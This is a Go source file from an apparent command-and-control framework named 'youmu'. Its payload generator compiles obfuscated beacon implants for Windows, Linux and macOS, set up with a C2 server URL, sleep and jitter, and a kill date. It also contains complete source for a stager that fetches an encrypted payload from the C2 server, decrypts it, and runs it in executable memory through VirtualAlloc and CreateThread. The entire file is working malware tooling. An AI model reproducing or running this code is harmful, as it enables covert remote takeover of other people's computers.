package server

import (
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
)

// PayloadGenerator generates youmu payloads for different platforms.
type PayloadGenerator struct {
	Module   string // Go module name
	BuildDir string // Output directory
}

// NewPayloadGenerator creates a new payload generator.
func NewPayloadGenerator(module, buildDir string) *PayloadGenerator {
	return &PayloadGenerator{
		Module:   module,
		BuildDir: buildDir,
	}
}

// GenerateConfig holds parameters for payload generation.
type GenerateConfig struct {
	ServerURL    string // C2 server URL
	RSAPublicKey string // RSA public key (PEM)
	SleepMs      int    // Initial sleep time
	Jitter       int    // Initial jitter percentage
	UserAgent    string // HTTP User-Agent
	GetURI       string // GET request URI
	SubmitURI    string // POST request URI
	KillDate     string // Kill date (RFC3339)
	TargetOS     string // Target OS (windows, linux, darwin)
	TargetArch   string // Target architecture (amd64, 386, arm64)
	Format       string // Output format (exe, dll, shellcode, service)
	Obfuscate    bool   // Use garble obfuscation
}

// Generate generates a youmu payload.
func (pg *PayloadGenerator) Generate(cfg GenerateConfig) (string, error) {
	// Set defaults
	if cfg.TargetOS == "" {
		cfg.TargetOS = "windows"
	}
	if cfg.TargetArch == "" {
		cfg.TargetArch = "amd64"
	}
	if cfg.Format == "" {
		cfg.Format = "exe"
	}
	if cfg.SleepMs == 0 {
		cfg.SleepMs = 60000
	}
	if cfg.Jitter == 0 {
		cfg.Jitter = 30
	}

	// Build output filename
	ext := ".exe"
	if cfg.TargetOS == "linux" || cfg.TargetOS == "darwin" {
		ext = ""
	}
	if cfg.Format == "dll" {
		ext = ".dll"
	}

	outputName := fmt.Sprintf("youmu_%s_%s%s", cfg.TargetOS, cfg.TargetArch, ext)
	outputPath := filepath.Join(pg.BuildDir, outputName)

	ldflags := pg.buildLdflags(cfg)

	// Build command
	var cmd *exec.Cmd
	if cfg.Obfuscate {
		// Use garble
		cmd = exec.Command("garble", "-tiny", "-literals", "-ldflags", ldflags, "-o", outputPath, "./cmd/youmu/")
	} else {
		cmd = exec.Command("go", "build", "-ldflags", ldflags, "-o", outputPath, "./cmd/youmu/")
	}

	cmd.Env = append(os.Environ(),
		"GOOS="+cfg.TargetOS,
		"GOARCH="+cfg.TargetArch,
		"CGO_ENABLED=0",
	)
	cmd.Dir = filepath.Join(pg.Module) // Project root

	output, err := cmd.CombinedOutput()
	if err != nil {
		return "", fmt.Errorf("build failed: %s\n%s", err, string(output))
	}

	return outputPath, nil
}

func (pg *PayloadGenerator) buildLdflags(cfg GenerateConfig) string {
	ldflags := fmt.Sprintf(
		"-s -w -trimpath -X %s/pkg/youmu.BuildServerURL=%s -X %s/pkg/youmu.BuildRSAPublicKey=%s -X %s/pkg/youmu.BuildSleepMs=%d -X %s/pkg/youmu.BuildJitter=%d",
		pg.Module, cfg.ServerURL,
		pg.Module, cfg.RSAPublicKey,
		pg.Module, cfg.SleepMs,
		pg.Module, cfg.Jitter,
	)

	if cfg.UserAgent != "" {
		ldflags += fmt.Sprintf(" -X %s/pkg/youmu.BuildUserAgent=%s", pg.Module, cfg.UserAgent)
	}
	if cfg.GetURI != "" {
		ldflags += fmt.Sprintf(" -X %s/pkg/youmu.BuildGetURI=%s", pg.Module, cfg.GetURI)
	}
	if cfg.SubmitURI != "" {
		ldflags += fmt.Sprintf(" -X %s/pkg/youmu.BuildSubmitURI=%s", pg.Module, cfg.SubmitURI)
	}
	if cfg.KillDate != "" {
		ldflags += fmt.Sprintf(" -X %s/pkg/youmu.BuildKillDate=%s", pg.Module, cfg.KillDate)
	}
	if cfg.TargetOS == "windows" {
		ldflags += " -H windowsgui"
	}
	return ldflags
}

// GenerateStager generates a small stager shellcode that downloads and executes the full beacon.
func (pg *PayloadGenerator) GenerateStager(serverURL, stageURI string, targetOS, targetArch string) ([]byte, error) {
	// Generate a small Go stager
	stagerCode := fmt.Sprintf(`package main

import (
	"crypto/tls"
	"crypto/aes"
	"crypto/cipher"
	"io"
	"net/http"
	"os"
	"syscall"
	"unsafe"
)

func main() {
	// Download encrypted stage
	client := &http.Client{
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		},
	}
	resp, err := client.Get("%s%s")
	if err != nil {
		os.Exit(1)
	}
	defer resp.Body.Close()

	data, err := io.ReadAll(resp.Body)
	if err != nil || len(data) < 32 {
		os.Exit(1)
	}

	// Decrypt: [16B key][16B iv][encrypted]
	key := data[:16]
	iv := data[16:32]
	encrypted := data[32:]

	block, err := aes.NewCipher(key)
	if err != nil {
		os.Exit(1)
	}
	mode := cipher.NewCBCDecrypter(block, iv)
	plaintext := make([]byte, len(encrypted))
	mode.CryptBlocks(plaintext, encrypted)

	// Remove PKCS7 padding
	padLen := int(plaintext[len(plaintext)-1])
	plaintext = plaintext[:len(plaintext)-padLen]

	// Execute in memory
	addr, _, _ := syscall.NewLazyDLL("kernel32.dll").NewProc("VirtualAlloc").Call(
		0, uintptr(len(plaintext)), 0x3000, 0x40)
	if addr == 0 {
		os.Exit(1)
	}

	copy(unsafe.Slice((*byte)(unsafe.Pointer(addr)), len(plaintext)), plaintext)

	// Create thread to execute
	syscall.NewLazyDLL("kernel32.dll").NewProc("CreateThread").Call(
		0, 0, addr, 0, 0, 0)

	// Wait forever
	select {}
}
`, serverURL, stageURI)

	// Write to temp file and compile
	tmpDir, err := os.MkdirTemp("", "youmu-stager-*")
	if err != nil {
		return nil, fmt.Errorf("create temp dir: %w", err)
	}
	defer os.RemoveAll(tmpDir)

	stagerPath := filepath.Join(tmpDir, "main.go")
	if err := os.WriteFile(stagerPath, []byte(stagerCode), 0644); err != nil {
		return nil, fmt.Errorf("write stager: %w", err)
	}

	// Initialize go module
	exec.Command("go", "mod", "init", "stager").Run()

	// Compile
	outputPath := filepath.Join(tmpDir, "stager.exe")
	cmd := exec.Command("go", "build", "-ldflags", "-s -w -trimpath -H windowsgui", "-o", outputPath, ".")
	cmd.Env = append(os.Environ(),
		"GOOS="+targetOS,
		"GOARCH="+targetArch,
		"CGO_ENABLED=0",
	)
	cmd.Dir = tmpDir

	output, err := cmd.CombinedOutput()
	if err != nil {
		return nil, fmt.Errorf("compile stager: %s\n%s", err, string(output))
	}

	return os.ReadFile(outputPath)
}

// ListFormats returns available output formats.
func ListFormats() []string {
	return []string{"exe", "dll", "shellcode", "service"}
}

// ListPlatforms returns available target platforms.
func ListPlatforms() []string {
	if runtime.GOOS == "windows" {
		return []string{"windows/amd64", "windows/386"}
	}
	return []string{
		"windows/amd64", "windows/386",
		"linux/amd64", "linux/386", "linux/arm64",
		"darwin/amd64", "darwin/arm64",
	}
}
